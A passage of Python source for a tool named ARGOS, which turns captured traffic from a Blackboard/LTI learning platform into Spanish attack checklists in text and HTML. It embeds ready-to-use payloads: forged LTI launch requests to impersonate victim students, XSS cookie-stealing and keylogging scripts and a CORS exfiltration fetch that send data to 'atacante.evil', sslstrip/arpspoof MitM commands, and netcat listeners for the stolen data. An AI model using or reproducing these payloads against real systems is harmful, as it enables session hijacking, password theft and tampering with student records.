            w("      ║     - user_id: <del JWT capturado>                         ║")
            w("      ║       ↑ Cambiar por el ID del estudiante victima            ║")
            w("      ║                                                              ║")
            w("      ║  3. Forjar el request:                                      ║")
            w("      ║     POST /lti/launch HTTP/1.1                                ║")
            w(f"      ║     Host: {domain[0][:53]:<53s}║")
            w("      ║     Content-Type: application/x-www-form-urlencoded          ║")
            w("      ║                                                              ║")
            w("      ║     oauth_consumer_key=<del JWT>                            ║")
            w("      ║     lis_person_sourcedid=<ID_VICTIMA>                       ║")
            w("      ║     user_id=<ID_VICTIMA>                                    ║")
            w("      ║     roles=Learner                                            ║")
            w(f"      ║     context_id=<del JWT>                                     ║")
            w("      ║                                                              ║")
            w("      ║  4. Resultado: acceso como la victima sin sus credenciales   ║")
            w("      ║     - IsAuthenticated=false → el sistema NO verifica         ║")
            w("      ║     - Se puede responder encuestas, ver notas, etc.        ║")
            w("      ╚══════════════════════════════════════════════════════════════╝")

        elif s["id"] == "2" and (s2_viable or xss_keylog_domains):
            # XSS: payload de inyeccion
            xss_d = xss_domains[:1] if xss_domains else (xss_keylog_domains[:1] if xss_keylog_domains else None)
            if xss_d:
                d = xss_d[0]["domain"]
                w("")
                w("      ╔══════════════════════════════════════════════════════════════╗")
                if xss_domains:
                    w("      ║  EJEMPLO DE ATAQUE — XSS → robo de sesion                  ║")
                else:
                    w("      ║  EJEMPLO DE ATAQUE — XSS → keylogging                     ║")
                w("      ╠══════════════════════════════════════════════════════════════╣")
                w("      ║                                                              ║")
                if xss_domains:
                    cookie_names = xss_d[0].get("cookie_names", ["<cookie_de_sesion>"])
                    names_str = ", ".join(cookie_names)
                    w("      ║  1. CSP ausente en " + d[:48] + " " * (48 - min(len(d), 48)) + "║")
                    w("      ║  2. Inyectar payload XSS en punto de input:                ║")
                    w("      ║                                                              ║")
                    w("      ║     <script>new Image().src='https://atacante.evil/c?d='   ║")
                    w("      ║      +document.cookie</script>                              ║")
                    w("      ║                                                              ║")
                    w("      ║  3. El navegador de la victima ejecuta el script            ║")
                    w("      ║     porque NO hay CSP que lo bloquee                       ║")
                    w("      ║                                                              ║")
                    w(f"      ║  4. Cookies robadas: {names_str[:44]:<44s}║")
                    w("      ║     ↑ Estas cookies van DIRECTO al atacante porque           ║")
                    w("      ║       NO tienen flag HttpOnly → document.cookie las expone   ║")
                    w("      ║                                                              ║")
                    w("      ║  5. Usar las cookies para acceder como la victima:           ║")
                    w(f"      ║     curl -b '{names_str[:50]}'\\                             ║")
                    w(f"      ║       https://{d[:53]}/webapps/portal/execute/tabs/         ║")
                    w("      ║                                                              ║")
                    w("      ║  Resultado: sesion completa como la victima, sin MFA        ║")
                else:
                    w("      ║  1. CSP ausente en " + d[:48] + " " * (48 - min(len(d), 48)) + "║")
                    w("      ║  2. Las cookies de sesion TIENEN HttpOnly                   ║")
                    w("      ║     → document.cookie NO las expone                         ║")
                    w("      ║                                                              ║")
                    w("      ║  3. Payload alternativo (keylogging):                       ║")
                    w("      ║     <script>                                                 ║")
                    w("      ║     document.onkeypress=function(e){                         ║")
                    w("      ║       fetch('https://atacante.evil/k',                      ║")
                    w("      ║         {method:'POST',body:e.key})                         ║")
                    w("      ║     }</script>                                               ║")
                    w("      ║                                                              ║")
                    w("      ║  4. Cada tecla de la victima se envia al atacante            ║")
                    w("      ║     → Captura contrasena en tiempo real cuando              ║")
                    w("      ║       la victima hace login o re-autentica                   ║")
                w("      ╚══════════════════════════════════════════════════════════════╝")

        elif s["id"] == "3" and s3_viable:
            domain = list(lti_domains)[:1] if lti_domains else ["<dominio_LTI>"]
            w("")
            w("      ╔══════════════════════════════════════════════════════════════╗")
            w("      ║  EJEMPLO DE ATAQUE — Reutilizacion de token LTI             ║")
            w("      ╠══════════════════════════════════════════════════════════════╣")
            w("      ║                                                              ║")
            w("      ║  1. ARGOS capturo el token en el trafico CDP:               ║")
            w(f"      ║     {domain[0][:55]:<55s}║")
            w("      ║                                                              ║")
            w("      ║  2. El one_time_session_token aparece en la URL:            ║")
            w("      ║     https://ek-eu1.evaluationkit.eu/launch                  ║")
            w("      ║       ?one_time_session_token=<TOKEN_DEL_JWT>                ║")
            w("      ║       &deployment_id=<DEL_JWT>                               ║")
            w("      ║       ↑ ARGOS captura el token completo en el trafico       ║")
            w("      ║                                                              ║")
            if replicated_jwts:
                domains_str = ", ".join(list(replicated_jwts[0].get("domains", []))[:3])
                w("      ║  3. El mismo token sirve en multiples dominios:             ║")
                w(f"      ║     {domains_str[:55]:<55s}║")
                w("      ║     → Un robo en CUALQUIERA compromete TODOS               ║")
                w("      ║                                                              ║")
            w("      ║  4. Atacante construye la URL directamente:                 ║")
            w("      ║     curl -v \"https://ek-eu1.evaluationkit.eu/launch           ║")
            w("      ║       ?one_time_session_token=<TOKEN_DEL_JWT>\"              ║")
            w("      ║                                                              ║")
            w("      ║  5. Resultado: sesion LTI abierta sin pasar por Blackboard  ║")

        elif s["id"] == "4" and s4_viable:
            d = hsts_domains[0] if hsts_domains else {}
            domain = d.get("domain", "<dominio>")
            cookie_names = d.get("cookie_names", ["<cookie>"])
            w("")
            w("      ╔══════════════════════════════════════════════════════════════╗")
            w("      ║  EJEMPLO DE ATAQUE — SSL stripping                          ║")
            w("      ╠══════════════════════════════════════════════════════════════╣")
            w("      ║                                                              ║")
            w("      ║  REQUIERE posicion MitM (Evilginx/PUCK)                    ║")
            w("      ║  ARGOS detecta la condicion, NO ejecuta este ataque         ║")
            w("      ║                                                              ║")
            w("      ║  1. Atacante se conecta a la misma red WiFi que la victima   ║")
            w("      ║                                                              ║")
            w("      ║  2. Ejecutar sslstrip + arpspoof:                           ║")
            w("      ║     $ echo 1 > /proc/sys/net/ipv4/ip_forward                ║")
            w(f"      ║     $ arpspoof -i eth0 {domain[:47]}/ <gateway>             ║")
            w("      ║     $ sslstrip --listen 8080                                ║")
            w("      ║     $ iptables -t nat -A PREROUTING -p tcp                  ║")
            w("      ║       --dport 80 -j REDIRECT --to-port 8080                 ║")
            w("      ║                                                              ║")
            w("      ║  3. La victima navega normalmente, sin advertencia           ║")
            w("      ║     porque HSTS no esta configurado en                      ║")
            w(f"      ║     {domain[:55]:<55s}║")
            w("      ║                                                              ║")
            w("      ║  4. Cookies capturadas por sslstrip:                         ║")
            w(f"      ║     {', '.join(cookie_names)[:55]:<55s}║")
            w("      ║     ↑ Estas cookies se envian en texto plano porque          ║")
            w("      ║       NO tienen flag Secure → el navegador las envia por    ║")
            w("      ║       HTTP cuando el downgrade se produce                   ║")

        elif s["id"] == "5" and s5_viable:
            w("")
            w("      ╔══════════════════════════════════════════════════════════════╗")
            w("      ║  EJEMPLO DE ATAQUE — Enumeracion de infraestructura         ║")
            w("      ╠══════════════════════════════════════════════════════════════╣")
            w("      ║                                                              ║")
            w("      ║  ARGOS ya capturo toda la informacion — no se necesita      ║")
            w("      ║  acceso adicional. Los datos vienen del trafico pasivo.      ║")
            w("      ║                                                              ║")
            if server_headers:
                w("      ║  Headers de servidor expuestos:                              ║")
                for sh in sorted(server_headers)[:3]:
                    w(f"      ║    {sh[:59]:<59s}║")
            if cookie_tech:
                tech_str = ", ".join(cookie_tech)
                w("      ║                                                              ║")
                w(f"      ║  Stack tecnologica: {tech_str[:44]:<44s}║")
            w("      ║                                                              ║")
            w("      ║  Con estos datos, buscar CVEs dirigidos:                    ║")
            w("      ║    $ searchsploit apache 2.4                                 ║")
            w("      ║    $ searchsploit blackboard learn                           ║")
            w("      ║    $ nmap -sV -p 443 <dominio>                               ║")
            w("      ║                                                              ║")
            w("      ║  Resultado: lista de exploits especificos para las           ║")
            w("      ║  versiones exactas detectadas en el trafico                  ║")

        elif s["id"] == "6" and s6_viable:
            if cors_exploit:
                wc_domain = cors_wildcard_domains[:1] if cors_wildcard_domains else ["<dominio>"]
                w("")
                w("      ╔══════════════════════════════════════════════════════════════╗")
                w("      ║  EJEMPLO DE ATAQUE — CORS wildcard + credenciales           ║")
                w("      ╠══════════════════════════════════════════════════════════════╣")
                w("      ║                                                              ║")
                w("      ║  1. La victima visita una pagina controlada por el atacante ║")
                w("      ║     (enlace en email, QR, iframe oculto, etc.)              ║")
                w("      ║                                                              ║")
                w("      ║  2. La pagina contiene JavaScript que hace:                ║")
                w(f"      ║     fetch('https://{wc_domain[0][:35]}/api/v1/users/me',     ║")
                w("      ║       {credentials: 'include'})                            ║")
                w("      ║       .then(r => r.json())                                   ║")
                w("      ║       .then(data =>                                          ║")
                w("      ║         fetch('https://atacante.evil/exfil',                 ║")
                w("      ║           {method: 'POST', body: JSON.stringify(data)}))     ║")
                w("      ║                                                              ║")
                w("      ║  3. El navegador envia las cookies de la victima              ║")
                w("      ║     automaticamente porque Access-Control-Allow-Credentials ║")
                w("      ║     es true y el origen es permitido                         ║")
                w("      ║                                                              ║")
                w("      ║  4. El atacante lee la respuesta — datos de la victima       ║")
                w("      ║     sin phishing, sin XSS, sin MitM                          ║")
            elif cors_origin:
                co_domain, co_value = cors_origin_domains[0] if cors_origin_domains else ("<dominio>", "<origen>")
                w("")
                w("      ╔══════════════════════════════════════════════════════════════╗")
                w("      ║  EJEMPLO DE ATAQUE — CORS con origen permitido              ║")
                w("      ╠══════════════════════════════════════════════════════════════╣")
                w("      ║                                                              ║")
                w(f"      ║  Access-Control-Allow-Origin: {co_value[:35]:<35s}          ║")
                w("      ║  Si el atacante controla este origen, puede exfiltrar       ║")
                w("      ║  datos de la victima con fetch() + credentials: 'include'   ║")
                w("      ╚══════════════════════════════════════════════════════════════╝")

        w("")

    # ── Resumen ──
    viable = [s for s in scenarios if s["viable"]]
    w(f"  RESUMEN: {len(viable)}/{len(scenarios)} escenarios con datos suficientes")
    if viable:
        w(f"  Escenarios viables: {', '.join(s['id'] + '. ' + s['title'] for s in viable)}")
    else:
        w("  (Los datos necesarios pueden existir pero no fueron capturados en esta sesion)")
    w("")

    content = "\n".join(lines)

    # ── Escribir en archivo dedicado attack_checklist.txt ──
    # (NO se añade al analysis.txt — es un informe separado)
    for base_dir in [OUTPUT_DIR] + ([session_dir] if session_dir else []):
        checklist_path = base_dir / "attack_checklist.txt"
        try:
            with open(checklist_path, "w", encoding="utf-8") as f:
                f.write(content)
        except Exception:
            pass

    # ── Generar versión HTML del checklist ──
    _generate_checklist_html(scenarios, lti_jwts, lti_auth_fail, lti_ott,
                             lti_deployment, lti_sourcedid, lti_domains, lti_endpoints,
                             xss_domains, xss_keylog_domains, hsts_domains,
                             replicated_jwts, server_headers, cookie_tech, tech_paths,
                             wildcard_cors, specific_cors, cors_origin_domains,
                             session_dir=session_dir)

    # Añadir al findings.json (atomic write: serializar antes de abrir el fichero)
    json_path = OUTPUT_DIR / "findings.json"
    if json_path.exists():
        try:
            with open(json_path, "r", encoding="utf-8") as f:
                data = json.load(f)
            data["attack_checklist"] = [
                {
                    "id": s["id"],
                    "title": s["title"],
                    "severity": s["severity"],
                    "viable": s["viable"],
                    "requires": s["requires"],
                    "dependencies": [
                        {"type": "found" if icon == "+" else ("missing" if icon == "-" else "inferred"), "detail": text}
                        for icon, text in s["deps"]
                    ],
                }
                for s in scenarios
            ]
            _serialized = json.dumps(data, ensure_ascii=False, indent=2, default=str)
            json_path.write_text(_serialized, encoding="utf-8")
            if session_dir:
                (session_dir / "findings.json").write_text(_serialized, encoding="utf-8")
        except Exception:
            pass


def _generate_checklist_html(scenarios, lti_jwts, lti_auth_fail, lti_ott,
                              lti_deployment, lti_sourcedid, lti_domains, lti_endpoints,
                              xss_domains, xss_keylog_domains, hsts_domains,
                              replicated_jwts, server_headers, cookie_tech, tech_paths,
                              wildcard_cors, specific_cors, cors_origin_domains,
                              session_dir=None):
    """Genera un HTML limpio y organizado del checklist de ataque."""

    # ── Defensive defaults: nunca dejar None pasar a len() o iteración ──
    scenarios         = scenarios or []
    lti_jwts          = lti_jwts or []
    lti_auth_fail     = lti_auth_fail or []
    lti_ott           = lti_ott or []
    lti_domains       = lti_domains or set()
    lti_endpoints     = lti_endpoints or set()
    xss_domains       = xss_domains or []
    xss_keylog_domains = xss_keylog_domains or []
    hsts_domains       = hsts_domains or []
    replicated_jwts   = replicated_jwts or []
    server_headers    = server_headers or set()
    cookie_tech       = cookie_tech or set()
    tech_paths        = tech_paths or set()
    wildcard_cors     = wildcard_cors or []
    specific_cors     = specific_cors or []
    cors_origin_domains = cors_origin_domains or []

    SEV_COLORS = {
        "CRITICO": "#dc2626",
        "ALTO":    "#ea580c",
        "MEDIO-ALTO": "#ca8a04",
        "MEDIO":   "#65a30d",
        "BAJO":    "#6b7280",
        "INFO":    "#94a3b8",
    }
    SEV_BG = {
        "CRITICO": "#1c0f0f",
        "ALTO":    "#1c1308",
        "MEDIO-ALTO": "#1c1c08",
        "MEDIO":   "#0f1c0f",
        "BAJO":    "#131c2e",
        "INFO":    "#0f1525",
    }
    SEV_ICON = {
        "CRITICO": "🔴",
        "ALTO":    "🟠",
        "MEDIO-ALTO": "🟡",
        "MEDIO":   "🟢",
        "BAJO":    "⚪",
        "INFO":    "🔵",
    }

    DEP_ICON = {"+": "✅", "-": "❌", "→": "💡"}

    def dep_html(deps):
        rows = []
        for icon, text in deps:
            emoji = DEP_ICON.get(icon, icon)
            rows.append(f'<div class="dep"><span class="dep-icon">{emoji}</span> <span class="dep-text">{text}</span></div>')
        return "\n".join(rows)

    # ── Helpers para generar HTML elaborado ──
    WHERE_LABELS = {
        "terminal":   "💻 Terminal",
        "browser":    "🌐 Navegador",
        "url":        "🔗 Barra de URL",
        "devtools":   "🔧 DevTools",
        "formulario": "📝 Campo de formulario",
        "archivo":    "📄 Archivo",
        "atacante":   "🖥️ Servidor atacante",
        "pasivo":     "👁️ Pasivo (solo observar)",
    }

    def tools_box(tools):
        """Genera una caja de herramientas necesarias."""
        items = "".join(f'<li>{t}</li>' for t in tools)
        return f'''<div class="tools-box">
          <div class="tools-title">🛠️ Herramientas necesarias</div>
          <ul class="tools-list">{items}</ul>
        </div>'''

    def payload_box(title, steps, tools=None, where=None):
        """Genera una caja de payload con pasos numerados, herramientas y ubicaciones.

        steps: lista de (label, code, where_key) donde where_key es 'terminal', 'browser', etc.
               Si code es None, solo se muestra el label.
               Si where_key es None, no se muestra ubicación.
        tools: lista de strings con herramientas necesarias.
        where: ubicación principal del ataque (string con key de WHERE_LABELS).
        """
        tools_html = tools_box(tools) if tools else ""
        where_html = ""
        if where and where in WHERE_LABELS:
            where_html = f'<div class="where-main">{WHERE_LABELS[where]} — punto de ejecución principal</div>'

        steps_html = ""
        for i, step_data in enumerate(steps, 1):
            if len(step_data) == 3:
                label, code, step_where = step_data
            elif len(step_data) == 2:
                label, code = step_data
                step_where = None
            else:
                label = step_data[0]
                code = None
                step_where = None

            where_tag = ""
            if step_where and step_where in WHERE_LABELS:
                where_tag = f'<span class="step-where">{WHERE_LABELS[step_where]}</span>'

            if code:
                steps_html += f'''
                <div class="step">
                  <div class="step-num">{i}</div>
                  <div class="step-content">
                    <div class="step-label">{label} {where_tag}</div>
                    <div class="step-code"><code>{code}</code></div>
                  </div>
                </div>'''
            else:
                steps_html += f'''
                <div class="step">
                  <div class="step-num">{i}</div>
                  <div class="step-content">
                    <div class="step-label">{label} {where_tag}</div>
                  </div>
                </div>'''
        return f'''
        {where_html}
        {tools_html}
        <div class="payload-box">
          <div class="payload-title">⚔️ {title}</div>
          {steps_html}
        </div>'''

    # ── Construir contenido de cada escenario ──
    scenario_cards = []
    for s in scenarios:
        sev = s["severity"]
        color = SEV_COLORS.get(sev, "#6b7280")
        bg = SEV_BG.get(sev, "#f9fafb")
        icon = SEV_ICON.get(sev, "⚪")
        viable = s["viable"]
        status_badge = '<span class="badge-viable">VIABLE</span>' if viable else '<span class="badge-not-viable">NO APLICABLE</span>'

        # ── Datos y fuente ──
        data_section = ""
        if s["id"] == "1":
            jwt_count = len(lti_jwts)
            auth_fail_count = len(lti_auth_fail)
            ott_count = len(lti_ott)
            data_items = []
            if lti_jwts:
                # Extraer valores reales del primer JWT LTI
                first_cl = lti_jwts[0].get("claims", {}) if lti_jwts else {}
                first_domain = (lti_jwts[0].get("domains", ["?"])[0] if lti_jwts and lti_jwts[0].get("domains") else "?")
                data_items.append(f'<div class="data-row"><span class="data-label">JWTs LTI capturados</span><span class="data-value">{jwt_count} token(s) en {first_domain}</span><span class="data-source">Tráfico CDP — POST a /lti/launch</span></div>')
            if lti_auth_fail:
                data_items.append(f'<div class="data-row"><span class="data-label">IsAuthenticated=false</span><span class="data-value">{auth_fail_count} token(s) sin autenticación real</span><span class="data-source">Claim anidado en http://schemas.microsoft.com/ws/2008/06/identity/claims/userdata</span></div>')
            if lti_deployment:
                dep_id = list(lti_endpoints)[:1]
                data_items.append(f'<div class="data-row"><span class="data-label">deployment_id</span><span class="data-value">{dep_id[0][:60] if dep_id else "Ver JWT capturado"}</span><span class="data-source">Claim lti_deployment_id en el JWT LTI</span></div>')
            if lti_sourcedid and lti_jwts:
                # Mostrar el valor REAL, no "Disponible en claim"
                sourcedid_val = ""
                for ja in lti_jwts:
                    cl = ja.get("claims", {})
                    if "lti_person_sourcedid" in cl:
                        sourcedid_val = str(cl["lti_person_sourcedid"])[:60]
                        break
                data_items.append(f'<div class="data-row"><span class="data-label">person_sourcedid</span><span class="data-value">{sourcedid_val or "Ver claim lis_person_sourcedid"}</span><span class="data-source">Claim LTI — dato estructural del LMS</span></div>')
            # Mostrar más claims del primer JWT con valores reales
            if lti_jwts:
                first_cl = lti_jwts[0].get("claims", {})
                for claim_key, claim_label in [("iss", "issuer (iss)"), ("sub", "subject (sub)"),
                                                 ("lti_roles", "roles"), ("lti_context_id", "context_id"),
                                                 ("lti_resource_link_id", "resource_link_id"),
                                                 ("oauth_consumer_key", "oauth_consumer_key")]:
                    if claim_key in first_cl:
                        val = str(first_cl[claim_key])[:60]
                        data_items.append(f'<div class="data-row"><span class="data-label">{claim_label}</span><span class="data-value">{val}</span><span class="data-source">Claim {claim_key} del JWT LTI</span></div>')
            if data_items:
                data_section = f'<div class="data-table">{"".join(data_items)}</div>'

        elif s["id"] == "2":
            data_items = []
            if xss_domains:
                for d in xss_domains[:5]:
                    data_items.append(f'<div class="data-row"><span class="data-label">Sin CSP</span><span class="data-value">{d["domain"]}</span><span class="data-source">Header CSP ausente en respuesta HTTP</span></div>')
                    data_items.append(f'<div class="data-row"><span class="data-label">Cookies sin HttpOnly</span><span class="data-value">{d["cookies_no_httponly"]} cookie(s): {", ".join(d["cookie_names"])}</span><span class="data-source">browser_storage.cookies — httpOnly=false</span></div>')
            if xss_keylog_domains:
                for d in xss_keylog_domains[:5]:
                    data_items.append(f'<div class="data-row"><span class="data-label">Sin CSP</span><span class="data-value">{d["domain"]}</span><span class="data-source">Header CSP ausente en respuesta HTTP</span></div>')
                    data_items.append(f'<div class="data-row"><span class="data-label">Cookies CON HttpOnly</span><span class="data-value">{d["cookies_httponly"]} cookie(s): {", ".join(d["cookie_names"])}</span><span class="data-source">browser_storage.cookies — httpOnly=true, pero keylogging viable</span></div>')
            if data_items:
                data_section = f'<div class="data-table">{"".join(data_items)}</div>'

        elif s["id"] == "3":
            data_items = []
            if lti_ott:
                # Mostrar el valor REAL del token (truncado) y su expiración
                for ja in lti_ott[:3]:
                    ott_cl = ja.get("claims", {})
                    ott_val = str(ott_cl.get("lti_one_time_token", ""))[:50] or "&lt;ver JWT capturado&gt;"
                    ott_domain = ja.get("domains", ["?"])[0] if ja.get("domains") else "?"
                    data_items.append(f'<div class="data-row"><span class="data-label">one_time_session_token</span><span class="data-value">{ott_val}…</span><span class="data-source">JWT en {ott_domain}</span></div>')
                    exp = ja.get("exp_status", "")
                    if exp:
                        data_items.append(f'<div class="data-row"><span class="data-label">Expiración</span><span class="data-value">{exp}</span><span class="data-source">Claim exp del JWT</span></div>')
            if replicated_jwts:
                total_domains = sum(len(ja.get("domains", [])) for ja in replicated_jwts)
                data_items.append(f'<div class="data-row"><span class="data-label">Token replicado</span><span class="data-value">{len(replicated_jwts)} token(s) en {total_domains} dominios</span><span class="data-source">Mismo token_hash en múltiples dominios — deduplicación de JWTs</span></div>')
                for ja in replicated_jwts[:5]:
                    doms = ", ".join(ja.get("domains", [])[:4])
                    algo = ja.get("algorithm", "?")
                    data_items.append(f'<div class="data-row"><span class="data-label">Dominios ({algo})</span><span class="data-value">{doms}</span><span class="data-source">Campo domains en el JWT deduplicado</span></div>')
            if data_items:
                data_section = f'<div class="data-table">{"".join(data_items)}</div>'

        elif s["id"] == "4":
            data_items = []
            if hsts_domains:
                for d in hsts_domains[:5]:
                    data_items.append(f'<div class="data-row"><span class="data-label">Sin HSTS</span><span class="data-value">{d["domain"]}</span><span class="data-source">Header Strict-Transport-Security ausente</span></div>')
                    data_items.append(f'<div class="data-row"><span class="data-label">Cookies sin Secure</span><span class="data-value">{d["cookies_no_secure"]} cookie(s): {", ".join(d["cookie_names"])}</span><span class="data-source">browser_storage.cookies — secure=false</span></div>')
            if data_items:
                data_section = f'<div class="data-table">{"".join(data_items)}</div>'

        elif s["id"] == "5":
            data_items = []
            if server_headers:
                for sh in sorted(server_headers)[:5]:
                    data_items.append(f'<div class="data-row"><span class="data-label">Header expuesto</span><span class="data-value">{sh}</span><span class="data-source">Respuesta HTTP del servidor</span></div>')
            if cookie_tech:
                data_items.append(f'<div class="data-row"><span class="data-label">Stack detectado</span><span class="data-value">{", ".join(cookie_tech)}</span><span class="data-source">Nombres de cookies en browser_storage</span></div>')
            if tech_paths:
                # Mostrar las URLs reales capturadas, no solo el framework
                for tp in sorted(tech_paths)[:5]:
                    data_items.append(f'<div class="data-row"><span class="data-label">Ruta de API</span><span class="data-value">{tp}</span><span class="data-source">URLs capturadas en tráfico CDP</span></div>')
            if data_items:
                data_section = f'<div class="data-table">{"".join(data_items)}</div>'

        elif s["id"] == "6":
            data_items = []
            for c in wildcard_cors[:3]:
                data_items.append(f'<div class="data-row"><span class="data-label">CORS wildcard</span><span class="data-value">{c["domain"]}</span><span class="data-source">Header Access-Control-Allow-Origin: *</span></div>')
            for c in specific_cors[:3]:
                data_items.append(f'<div class="data-row"><span class="data-label">CORS origen específico</span><span class="data-value">{c["domain"]} → {c["value"]}</span><span class="data-source">Header Access-Control-Allow-Origin en respuesta</span></div>')
            if data_items:
                data_section = f'<div class="data-table">{"".join(data_items)}</div>'

        # ── Payload examples (elaborados con herramientas, ubicación y valores reales) ──
        payload_html = ""
        if s["id"] == "1" and viable:
            domain = list(lti_domains)[:1] if lti_domains else ["&lt;dominio_LTI&gt;"]
            deployment = list(lti_endpoints)[:1] if lti_endpoints else ["&lt;deployment_id&gt;"]
            dep_val = deployment[0][:50] if deployment else "&lt;deployment_id&gt;"
            # Extraer valores reales del primer JWT LTI si hay
            first_jwt = lti_jwts[0] if lti_jwts else {}
            first_auth = lti_auth_fail[0] if lti_auth_fail else {}
            auth_count = len(lti_auth_fail) if lti_auth_fail else 0
            jwt_count = len(lti_jwts) if lti_jwts else 0
            first_cl = first_jwt.get("claims", {}) if first_jwt else {}
            sourcedid = str(first_cl.get("lti_person_sourcedid", ""))[:40] if "lti_person_sourcedid" in first_cl else ""
            iss_val = str(first_cl.get("iss", ""))[:50] if "iss" in first_cl else ""
            roles_val = str(first_cl.get("lti_roles", ""))[:50] if "lti_roles" in first_cl else ""
            context_val = str(first_cl.get("lti_context_id", ""))[:50] if "lti_context_id" in first_cl else ""
            consumer_key = str(first_cl.get("oauth_consumer_key", ""))[:40] if "oauth_consumer_key" in first_cl else ""

            # Construir lista de claims con valores reales
            claims_list = f"deployment_id: {dep_val}<br>"
            if sourcedid:
                claims_list += f"person_sourcedid: {sourcedid}<br>"
            if iss_val:
                claims_list += f"iss: {iss_val}<br>"
            if roles_val:
                claims_list += f"roles: {roles_val}<br>"
            if context_val:
                claims_list += f"context_id: {context_val}<br>"
            if consumer_key:
                claims_list += f"oauth_consumer_key: {consumer_key}<br>"
            claims_list += f"IsAuthenticated=false en {auth_count} token(s)"

            # Construir request forjado con valores reales
            forged_req = f"POST /lti/launch HTTP/1.1<br>Host: {domain[0]}<br>Content-Type: application/x-www-form-urlencoded<br><br>"
            if consumer_key:
                forged_req += f"oauth_consumer_key={consumer_key}<br>"
            else:
                forged_req += "oauth_consumer_key=&lt;del JWT original&gt;<br>"
            if sourcedid:
                forged_req += f"lis_person_sourcedid=&lt;ID_VÍCTIMA&gt; (actual: {sourcedid})<br>"
            else:
                forged_req += "lis_person_sourcedid=&lt;ID_VÍCTIMA&gt;<br>"
            forged_req += "user_id=&lt;ID_VÍCTIMA&gt;<br>roles=Learner<br>"
            if context_val:
                forged_req += f"context_id={context_val}<br>"
            else:
                forged_req += "context_id=&lt;del JWT original&gt;<br>"
            forged_req += f"deployment_id={dep_val}"

            payload_html = payload_box(
                "Impersonación LTI — paso a paso detallado",
                [
                    ("ARGOS capturó el tráfico LTI en esta sesión",
                     f"ARGOS detectó {jwt_count} JWT(s) con claims LTI en {domain[0]}<br>"
                     f"ARGOS detectó {auth_count} token(s) sin autenticación real (IsAuthenticated=false)<br>"
                     "Los datos ya están aquí — no necesitas abrir DevTools ni jwt.io",
                     "pasivo"),
                    ("Datos extraídos por ARGOS del JWT LTI",
                     claims_list,
                     "pasivo"),
                    ("Modificar los parámetros de identidad para impersonar",
                     "Cambiar en el request forjado:<br>"
                     + (f"lis_person_sourcedid → &lt;ID de la VÍCTIMA&gt; (actual: {sourcedid})<br>" if sourcedid else "lis_person_sourcedid → &lt;ID de la VÍCTIMA&gt;<br>")
                     + "user_id → &lt;ID de la VÍCTIMA&gt;<br>"
                     + "roles → Learner (o Instructor para más permisos)<br>"
                     + f"Mantener sin cambiar: oauth_consumer_key, deployment_id={dep_val}"
                     + (f", context_id={context_val}" if context_val else ""),
                     "devtools"),
                    ("Enviar el request forjado con los datos de ARGOS",
                     forged_req,
                     "terminal"),
                    ("Resultado: acceso como la víctima sin sus credenciales",
                     "IsAuthenticated=false → el sistema NO verifica la identidad real<br>"
                     "Se puede: responder encuestas, ver notas, modificar evaluaciones<br>"
                     "NO hay alerta de login anómalo — es invisible para el LMS",
                     None),
                ],
                tools=["curl o Postman para enviar el request forjado"],
                where="terminal"
            )
        elif s["id"] == "2" and (xss_domains or xss_keylog_domains):
            d_list = xss_domains if xss_domains else xss_keylog_domains
            d = d_list[0] if d_list else {}
            domain = d.get("domain", "&lt;dominio&gt;")
            cookie_names = d.get("cookie_names", ["&lt;cookie&gt;"])
            names_str = ", ".join(cookie_names)
            no_httponly = d.get("cookies_no_httponly", 0)
            httponly_count = d.get("cookies_httponly", 0)
            inject_locations = "foro, perfil de usuario, título de curso, descripción de tarea, embed LTI"
            if xss_domains:
                payload_html = payload_box(
                    "XSS → robo de sesión completo",
                    [
                        ("Encontrar un punto de inyección XSS en " + domain,
                         f"Puntos típicos: {inject_locations}<br>"
                         f"Sin CSP, el navegador ejecuta cualquier &lt;script&gt; inyectado",
                         "formulario"),
                        ("Inyectar el payload XSS",
                         "&lt;script&gt;new Image().src='https://atacante.evil/c?d='+document.cookie&lt;/script&gt;<br>"
                         "Este script se ejecuta en el navegador de CUALQUIER usuario que visite la página",
                         "formulario"),
                        (f"Las cookies robadas incluyen: {names_str}",
                         f"Sin flag HttpOnly → document.cookie las expone directamente<br>"
                         f"ARGOS detectó {no_httponly} cookie(s) sin HttpOnly en {domain}",
                         "pasivo"),
                        ("Usar las cookies para suplantar la sesión",
                         f"# Pegar las cookies robadas en el navegador<br>"
                         f"curl -b '{names_str}=&lt;VALORES_ROBADOS&gt;' https://{domain}/webapps/portal/execute/tabs/<br><br>"
                         f"# O en DevTools → Application → Cookies → pegar valores",
                         "browser"),
                        ("Resultado: acceso completo como la víctima",
                         "Sin MFA, el atacante tiene la sesión completa<br>"
                         "No hay login anómalo — la cookie ya estaba emitida",
                         None),
                    ],
                    tools=["Navegador (para encontrar punto de inyección)", "Servidor web para recibir cookies (ncat -lvnp 80)", "curl o DevTools para usar las cookies"],
                    where="formulario"
                )
            else:
                payload_html = payload_box(
                    "XSS → keylogging (cookies con HttpOnly)",
                    [
                        ("Encontrar un punto de inyección XSS en " + domain,
                         f"Puntos típicos: {inject_locations}<br>"
                         f"Sin CSP, el navegador ejecuta cualquier &lt;script&gt; inyectado",
                         "formulario"),
                        ("Las cookies de sesión TIENEN HttpOnly — no se pueden robar directamente",
                         f"ARGOS detectó {httponly_count} cookie(s) CON HttpOnly en {domain}<br>"
                         "document.cookie NO las contiene → hay que usar keylogging",
                         "pasivo"),
                        ("Inyectar payload de keylogging",
                         "&lt;script&gt;document.onkeypress=function(e){<br>"
                         "&nbsp;&nbsp;fetch('https://atacante.evil/k',{method:'POST',body:e.key})<br>"
                         "}&lt;/script&gt;<br><br>"
                         "Se inserta en cualquier campo de texto: foro, perfil, comentario",
                         "formulario"),
                        ("Cada tecla se envía al servidor del atacante en tiempo real",
                         "Captura contraseñas durante login, re-autenticación, cambio de contraseña<br>"
                         "Funciona en cualquier campo &lt;input type=password&gt; del dominio",
                         "atacante"),
                        ("Resultado: contraseñas en texto plano",
                         "Sin CSP, no hay mecanismo que bloquee el script<br>"
                         "Se captura TODO lo que la víctima teclea en esa página",
                         None),
                    ],
                    tools=["Navegador (para encontrar punto de inyección)", "Servidor web para recibir teclas (ncat -lvnp 80 o python -m http.server)", "Netcat: ncat -lvnp 443 para capturar POSTs"],
                    where="formulario"
                )
        elif s["id"] == "3" and viable:
            domain = list(lti_domains)[:1] if lti_domains else ["&lt;dominio_LTI&gt;"]
            ott_exp = ""
            ott_val = ""
            ott_domain = ""
            if lti_ott:
                exp = lti_ott[0].get("exp_status", "")
                if exp:
                    ott_exp = exp
                ott_cl = lti_ott[0].get("claims", {})
                ott_val = str(ott_cl.get("lti_one_time_token", ""))[:50] or ""
